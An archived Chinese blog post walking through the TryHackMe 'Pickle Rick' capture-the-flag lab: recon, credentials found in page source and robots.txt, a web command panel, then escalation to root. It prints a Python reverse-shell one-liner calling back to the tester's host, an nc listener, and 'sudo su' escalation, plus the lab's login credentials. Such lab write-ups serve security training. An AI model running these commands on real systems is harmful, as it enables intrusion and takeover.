---
title: Tryhackme-easy-Pickle Rick
author: Wh1teJ0ker
blog_name: Wh1teJ0kerのBlog
blog_url: https://wh1tej0ker.github.io/
source_url: https://wh1tej0ker.github.io/post/tryhackmeeasypickle-rick-1vlraf.html
published_at: '2024-08-14'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: Ladder@日常练习
license: 版权归原作者所有
content_hash: sha256:a67700c657da34ddcf7071c200d838dbf6f9c8096899d45cda93a408220ee927
---

> **原文标题**：Tryhackme-easy-Pickle Rick
> **作者 / 博客**：Wh1teJ0ker（[Wh1teJ0kerのBlog](https://wh1tej0ker.github.io/)）
> **原文链接**：<https://wh1tej0ker.github.io/post/tryhackmeeasypickle-rick-1vlraf.html>
> **发布日期**：2024-08-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

August 14, 2024 ·  ·

目录

# Tryhackme-easy-Pickle Rick

# 前言

一个简单靶场，kali环境有些小问题，这次是windows下做的

A Rick and Morty CTF. Help turn Rick back into a human!

# 过程

首先给出一个页面

```
Listen Morty... I need your help, I've turned myself into a pickle again and this time I can't change back!

I need you to *BURRRP*....Morty, logon to my computer and find the last three secret ingredients to finish my pickle-reverse potion. The only problem is, I have no idea what the *BURRRRRRRRP*, password was! Help Morty, Help!
```

很明显提示说使用burpsuite

通过抓包得到一条提示信息

```
Note to self, remember username!
Username: R1ckRul3s
```

先使用扫描存在的端口，发现存在了两个开放端口

```
2024/2/23 23:27:09    开始扫描...
10.10.242.108:22
10.10.242.108:80
```

然后来扫一下目录

```
login.php
robots.txt
```

在robots.txt下发现存在字符串，当作密码

```
Wubbalubbadubdub
```

login.php尝试登录，登陆后成功跳转portal.php

存在一个可能是命令执行的窗口，ls后查看

```
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

访问Sup3rS3cretPickl3Ingred.txt，得到第一个flag

在clue.txt发现一段话

```
Look around the file system for the other ingredient.
```

denied.php禁止访问

开始反弹shell

```
python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.8.71.162 ",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'
```

```
nc -nlvp 1234
```

​

![](./images/01.webp)

​

成功反弹后进行提权操作

```
sudo -l
```

发现当前甚至没有设置基础密码

```
Matching Defaults entries for www-data on ip-10-10-242-108.eu-west-1.compute.internal:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ip-10-10-242-108.eu-west-1.compute.internal:
    (ALL) NOPASSWD: ALL
```

```
sudo su
```

成功提权

然后查找相应的两个flag

```
cat "second ingredients"
```

​

![](./images/02.webp)

​

```
cat ./3rd.txt
```

​

![](./images/03.webp)

​

‍

[Tryhackme-easy-Basic Pentesting](https://wh1tej0ker.github.io/post/tryhackmeeasybasic-pentesting-21olpr.html)
[Tryhackme-easy-RootMe](https://wh1tej0ker.github.io/post/tryhackmeeasyrootme-1bz4w8.html)
